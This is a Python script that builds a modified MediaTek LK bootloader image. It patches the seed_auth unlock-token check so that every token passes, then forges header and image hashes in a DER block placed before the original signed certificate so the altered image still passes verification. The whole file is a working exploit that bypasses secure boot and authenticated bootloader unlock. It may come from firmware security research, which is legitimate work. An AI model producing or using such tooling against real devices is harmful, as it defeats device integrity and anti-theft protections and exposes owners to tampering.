#!/usr/bin/env python3
"""lk_patch_build.py — build a patched LK container whose modified sub-image still passes the bootloader's
certificate verification (hash-override block in front of the untouched, signed cert2).

usage: python -I lk_patch_build.py <lk_partition.img> <sub-image> <patch-name>[,<patch-name>...] <out.img>

The patch is applied inside the sub-image's data; the image hash and header hash are recomputed and
written into a DER [0] block placed before the original cert2 (the MediaTek verifier takes the first
OID 2.16.886.2454.2.1 / 2.4 it finds, while it verifies the signature over the untouched original
certificate — see pl_verify_emu.py / b2_verify_emu.py for the emulation evidence). The cert2 header size
is updated and everything after it is shifted; the output keeps the input's size (zero padding).
Offline only: nothing here touches a device.
"""
import hashlib
import json
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))  # -I drops the script directory

import pl_verify_emu as m

# name -> (offset inside the sub-image data, expected original bytes, replacement bytes)
# seed_auth(mode, data, len): verifies the server-signed unlock token. "mov w0, #0; ret" makes every
# token "valid" (fastboot handler "unlock" and the boot-time "unlock2" check both call it).
PATCHES = {
    "seed_auth_zero": (0x62690, bytes.fromhex("fd7bbda9fc5701a9"), bytes.fromhex("00008052c0035fd6")),
}


def build(container, target, names):
    info = m.parse_container(container)[target]
    c = bytearray(container)
    hdr_off, dsize = info["hdr"], info["dsize"]
    data_off = hdr_off + 0x200
    applied = []
    for name in names:
        off, orig, new = PATCHES[name]
        p = data_off + off
        if bytes(c[p:p + len(orig)]) != orig:
            raise SystemExit("patch %s: original bytes mismatch at sub-image +0x%x: %s" % (
                name, off, bytes(c[p:p + len(orig)]).hex()))
        c[p:p + len(new)] = new
        applied.append(dict(name=name, sub_image=target, data_offset=off, old=orig.hex(), new=new.hex()))
    hh = hashlib.sha256(bytes(c[hdr_off:hdr_off + 0x200])).digest()
    raw = bytes(c[data_off:data_off + dsize])
    ih = hashlib.sha256(raw + b"\0" * ((-len(raw)) % 16)).digest()
    orig_cert2 = bytes(c[info["c2"] + 0x200:info["c2"] + 0x200 + info["c2len"]])
    new_cert2 = m.override_block(hh, ih) + orig_cert2
    start = info["c2"] + 0x200
    end = start + m.align16(info["c2len"])
    grown = m.align16(len(new_cert2)) - (end - start)
    out = bytearray(bytes(c[:start]) + new_cert2 + bytes(m.align16(len(new_cert2)) - len(new_cert2)) + bytes(c[end:]))
    struct.pack_into("<I", out, info["c2"] + 4, len(new_cert2))
    if grown > 0:
        out = out[:len(container)]            # keep the partition size (the tail is zero padding)
    elif len(out) < len(container):
        out += bytes(len(container) - len(out))
    assert len(out) == len(container)
    info2 = m.parse_container(bytes(out))
    manifest = dict(source_size=len(container), target=target, patches=applied,
                    header_hash=hh.hex(), image_hash=ih.hex(),
                    cert2_offset=info["c2"], cert2_len_old=info["c2len"], cert2_len_new=len(new_cert2),
                    growth=grown, sub_images={k: dict(hdr=v["hdr"], dsize=v["dsize"]) for k, v in info2.items()},
                    sha256=hashlib.sha256(bytes(out)).hexdigest())
    return bytes(out), manifest


def main():
    sys.stdout.reconfigure(encoding="utf-8")
    container = open(sys.argv[1], "rb").read()
    out, manifest = build(container, sys.argv[2], sys.argv[3].split(","))
    open(sys.argv[4], "wb").write(out)
    json.dump(manifest, open(sys.argv[4] + ".json", "w"), indent=1)
    print("written %s  sha256 %s  cert2 %d -> %d bytes (growth %d)" % (
        sys.argv[4], manifest["sha256"], manifest["cert2_len_old"], manifest["cert2_len_new"], manifest["growth"]))
    for k, v in manifest["sub_images"].items():
        print("  %-13s hdr 0x%06x dsize 0x%x" % (k, v["hdr"], v["dsize"]))


if __name__ == "__main__":
    main()
